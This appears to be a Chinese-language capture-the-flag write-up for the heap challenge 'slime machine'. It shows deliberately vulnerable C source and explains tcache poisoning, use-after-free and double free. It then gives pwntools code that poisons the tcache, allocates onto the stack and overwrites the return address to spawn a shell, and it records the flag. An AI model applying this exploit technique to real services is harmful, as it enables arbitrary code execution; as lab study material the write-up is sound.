#Pwn

## 題目

**slime machine**

Slime
Author: naup96321
並附了 nc 連線和原始檔案 `dist/share/slime_machine.c`，簡化後
```c
char *slime_ptrs[0x20];
int slime_size[0x20];
int slime_status[0x20];
int idx = 0;

int shell() { system("/bin/sh");}

void init() {
    setvbuf(stdin, 0, _IONBF, 0);
    setvbuf(stdout, 0, _IONBF, 0);
}

int read_num() {
    int num; scanf("%d", &num);
    return num;
}

void menu() {
    puts("=== NAUP'S SLIME MACHINE ===");
    puts("1) Create BLUE SLIME");
    puts("2) Create GREEN SLIME");
    puts("3) Get SLIME information");
    puts("4) Set SLIME information");
    puts("5) KILL SLIME");
    puts("6) End");
    printf("# ");
}

void create() {
    int size;
    if (idx >= 0x20) return;

    printf("size:\n"); scanf("%d", &size);
    if (size <= 0x20 || size >=0x70){
        printf('size err!');
        return;
    } 

    slime_ptrs[idx] = malloc(size);
    slime_size[idx] = size;
    slime_status[idx] = 1;
    
    printf("Create: SLIME[%d]\n", idx);
    idx++;
}

void create2() {...}

void get() {
    int idx;
    printf("idx:\n"); scanf("%d", &idx);
    if (slime_status[idx]) 
        printf("SLIME[%d]: %s\n", idx, slime_ptrs[idx]);
}

void set(){
    int idx;
    printf("idx:\n"); scanf("%d", &idx);
    printf("str:\n");  read(0, slime_ptrs[idx], slime_size[idx]);
}

void delete() {
    int idx;
    printf("idx:\n"); scanf("%d", &idx);
    if (slime_ptrs[idx] && slime_status[idx]) {
        free(slime_ptrs[idx]);
        slime_status[idx] = 0;
    }
}

int a=1;
int main(void) {
    init();
    size_t stack_var;
    printf("gift: %p \n", (char *)&stack_var);
    while(a) {
        menu();
        switch(read_num()) {
        case 1:
            create(); break;
        case 2:
            create2(); break;
        case 3:
            get(); break;
        case 4:
            set(); break;
        case 5:
            delete(); break;
        case 6:
            a=0; break;
        }
    }
    return 0;
}
```

### Tcache 操作
#### Tcache
![[Tcache.png]]
##### 流程
- 第一次 malloc 放入`tcache_perthread_struct`
- 若 chunk < small bin size，放入fastbin 或 unsorted bin
- 看對應大小的 tcache 有沒有滿
	- 沒滿 -> 放入 tcache
	- 滿 -> 放進 fastbin 或 unsorted bin
- 重新申請 chunk 且申請的大小符合 tcache 的範圍時，從 tcache 中取出 chunk
	- tcache 為空時，
	  如果 fastbin、small bin、unsorted bin 中有符合大小的 chunk -> 將這些 bin 中的 chunk 放入 tcache，直到填滿，再從 tcache 中取出。

#### Tcache poisoning
竄改已釋放記憶體區塊（Chunk）中的 `fd` 指標，欺騙 `malloc()` 回傳攻擊者指定的記憶體位址
##### 流程
1. 連續申請兩個大小相同的 Chunk（`A` 與 `B`）。
2. 依序 free `A` 、 `B`，使進入同一個 Tcache bin（鏈結順序： `B -> A`）。 
3. 將 `B` 的 `next` 指標覆寫為目標位址 
4. 呼叫一次 `malloc()`，回傳區塊 `B`，並將 Tcache 串列 head 指向偽造的目標位址
5. 再次呼叫 `malloc()`，回傳目標位址的指標 -> 能對該處進行任意讀寫

#### UAF(use after free)
free 指標會把指標指向的 chunk free 掉
如果 free 掉後沒有清空 pointer -> 產生 dangling pointer
後續繼續在這個 chunk 上做操做就是 UAF

#### Double free
free 同一塊 chunk 兩次，Tcache or fast bin 鍊上會出現兩次相同的 chunk，再次 malloc 時，chunk 還在鏈表，變成了既被 free 又被 allocate 的狀況

---
## 解題
助教 writeup[^1]
1. 觀察題目，很明顯目標是呼叫 `shell()`
2. 原始碼的功能中，`create`、`delete`、`set` 最需要留意，分別 `malloc()`、`free()`、`read()` -> 可進行 [[#Tcache poisoning]] 
   >[!abstract] read()
   >`read(int fd, void *buf, size_t count)`
   >- `read(0, ptr, size)`：從標準輸入（stdin，`fd` 0）最多讀取 `size` 個位元組，直接寫入 `ptr` 指向的記憶體位址
   
3. Tcache poisoning 攻擊流程：`malloc()` 兩個一樣大小的空間 -> `free()` -> 修改第二個的 next 指標 -> 重新 `malloc()`、控制回傳的記憶體位址 -> 透過題目送的 `stack_var` 算 payload 呼叫 `shell()`
	1. `malloc()` 兩個一樣大小的空間 -> `free()`
	   ```python
		def create1(size):
			r.sendlineafter(b"# ", b'1')
			r.sendlineafter(b"size:\n", str(size).encode())
		def delete(idx):
			r.sendlineafter(b"# ", b'5')
			r.sendlineafter(b"idx:\n", str(idx).encode())
		
		create1(0x60)   # idx = 0
		create1(0x60)   # idx = 1
		delete(0)
		delete(1)
	   ```
	   目前 tcache：`tcache -> 1 -> 0 -> NULL`
	1. 改第二個的 next 指標 -> 
	   ```python
		def set_info(idx, data):
		    r.sendlineafter(b"# ", b'4')
		    r.sendlineafter(b"idx:\n", str(idx).encode())
		    r.sendlineafter(b"str:\n", data)
		set_info(1, p64(stack_var))
	   ```
	   目前 `tcache：tcache -> 1 -> stack_var -> ...`
	2. 重新 `malloc()`、控制回傳的記憶體位址
	   ```python
	   create1(0x60)   # idx = 2
	   create1(0x60)   # idx = 3
	   ```
	   第一次 malloc：`tcache -> stack_var -> ...`：取得 slime_1
	   第二次 malloc：取得、跳到 `stack_var`
	3. 算 payload、呼叫 `shell()`
	   stack frame：
	   ```
	   ┌─────────────────────┐  高位址 (0xFFFFFFFF)
		│   return address    │ 
		├─────────────────────┤
		|    saved RBP 位置    |    ← 8 bytes
		├─────────────────────┤
		│      stack_var      │    ← 8 bytes 
		└─────────────────────┘  低位址 (0x00000000)
	   ```
	   payload = 8 bytes + 8 bytes = 16 byte
	   填完 payload，修改 return address 為 `shell()` address，從原始碼看，為了不影響 RBP 內容，從 `0x40123B` 切入呼叫 shell
	   ![[W9-4_shell.png]]
	   ```python
		payload = b'A'*16 # size(stack_var) + saved RBP
		shell_addr = 0x40123B
		set_info(3, payload + p64(shell_addr))
	   ```
	4. 結束並進入 shell
	   ```python
	   r.sendlineafter(b'#', b'6')
		r.interactive()
	   ```
1. 獲得 flag
   ![[W9-4_flag.png|539]]
2. flag = `CTF{slime_is_so_cute_and_also_dangerous@never_stop_heap_grooming!!!}`
   





[^1]: [Pwn-heap note 2](https://hackmd.io/community/@naup96321/ryDzdYbjA?utm_source=preview-mode&utm_medium=rec)
